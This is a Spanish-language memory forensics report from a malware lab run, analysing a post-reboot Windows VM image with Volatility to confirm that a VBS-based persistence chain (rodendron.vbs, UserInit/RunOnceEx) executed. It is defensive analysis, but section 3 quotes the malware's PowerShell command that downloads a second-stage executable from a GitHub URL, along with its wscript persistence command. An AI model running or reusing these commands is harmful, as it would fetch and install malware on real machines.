# Análisis de memoria — core post-reboot F23 (rodendron/persistencia activa)

Fecha análisis: 2026-12-17
Imagen: `derived/lab/dyn/f23-systemsp/f23run1-postreboot.raw` (8,5 GB flat, convertida desde core ELF64 VirtualBox con `scripts/dynamic/vboxcore2raw.py` — las direcciones físicas están en `p_paddr`, no `p_vaddr`)
Herramienta: Volatility 3 Framework 2.28.2, símbolos ntkrnlmp descargados automáticamente.
Sistema: Windows 10 19041 x64, 2 vCPU. SystemTime captura: 2026-12-17 12:47:21 UTC (~2 min tras boot).

## 1. Procesos (pslist/psscan)

- Boot a las 12:45:20; `userinit.exe` lanzado 12:46:07 (procesa la cadena UserInit modificada).
- **No hay wscript.exe/powershell.exe activos** en pslist: los procesos de la cadena de persistencia ya habían terminado en el instante de la captura.
- psscan revela **dos `cmd.exe` padre-hijo (PID 5076→5900) creados y terminados en 12:47:11-12:47:13**, 8 segundos antes de la captura — ventana compatible con la ejecución de comandos de la persistencia.
- MsMpEng (Defender) y sysmon64 presentes; sin procesos de inyección evidentes en la lista.

## 2. Recuperación de artefactos por strings físicos

Escaneo ASCII+UTF16LE sobre la imagen flat con offsets físicos:

| patrón | ocurrencias | interpretación |
|---|---|---|
| `wscript.exe` | 920 | actividad intensa de scripting en la sesión |
| `Windows Compatibility Agent` | 291 | la segunda etapa fue procesada activamente en memoria |
| `boycots563` (usuario GitHub) | 65 | comandos de descarga presentes en memoria |
| `rodendron` | 48 | script de persistencia post-reboot |
| `max.vbs` | 34 | payload principal SystemSP |
| `babuchen` | 19 | orquestador destructivo |
| `dlldll.vbs` | 6 | persistencia del batch embebido TREZ |

## 3. Evidencia recuperada clave

### 3.1 Comando de descarga de segunda etapa (ETW PowerShell en memoria, offset 0x109040760)

```text
HostApplication=C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -Command
Invoke-WebRequest -Uri 'https://github.com/boycots563/wlt56/raw/main/Windows%20Compatibility%20Agent.exe'
-OutFile 'C:\Users\analyst\AppData\Local\Temp\Windows Compatibility Agent.exe'
```

Confirma en memoria lo observado en vivo: la persistencia post-reboot ejecuta el downloader de la segunda etapa. En el laboratorio la descarga no completó por la barrera TLS (misma limitación documentada en F22/F23).

### 3.2 Comando de ejecución de persistencia (offset 0x143f6dc14)

```text
"C:\Windows\System32\wscript.exe" "C:\ProgramData\SystemSP\SystemSP\rodendron.vbs" /elevated
```

Instancia exacta de la cadena RunOnceEx/UserInit consumida en el arranque.

### 3.3 Restos de scripts VBS

Múltiples instancias de `CreateObject("Wscript.Shell")` y `Shell.Application` en memoria alta (0x12e0000000+), consistentes con los mecanismos de elevación/ejecución de los scripts SystemSP ya extraídos de disco — la memoria confirma que fueron cargados e interpretados, no solo presentes en filesystem.

## 4. Valor probado del core

1. La cadena de persistencia **sí se ejecutó tras el reboot** (duda razonable por la ausencia en pslist): la evidencia ETW/comandos en memoria lo confirma.
2. El core etiquetado `postreboot-rodendron` es auténtico para esa ventana: boot 12:45:20, captura 12:47:21, userinit 12:46:07, últimos cmd de la cadena 12:47:11-13.
3. Los artefactos recuperados de memoria coinciden exactamente con los scripts de disco — no hay indicio de variantes inyectadas o contenido adicional oculto en la ejecución script.

## 5. Limitaciones

- Los procesos de la cadena habían terminado: no fue posible dumpear memoria de proceso viva de wscript/powershell (sus espacios de direcciones ya liberados parcialmente).
- La segunda etapa (Windows Compatibility Agent) no llegó a descargarse — no hay contenido PE recuperable de ella en memoria.
- `windows.malfind`/`netscan` no aportaron prioridad frente a la evidencia directa; disponibles para iteración futura.
- Nota de reloj: los timestamps son reloj de guest; la correlación con logs de infra del host tiene skew por sincronización post-boot.

## 6. Artefactos generados

- `scripts/dynamic/vboxcore2raw.py` — conversor reusable ELF64-core-VirtualBox → raw flat.
- `derived/lab/dyn/f23-systemsp/f23run1-postreboot.raw` — imagen flat (regenerable desde el core).
- `derived/lab/dyn/f23-systemsp/f23-core-pslist.txt`, `f23-core-psscan.txt` — listados completos.
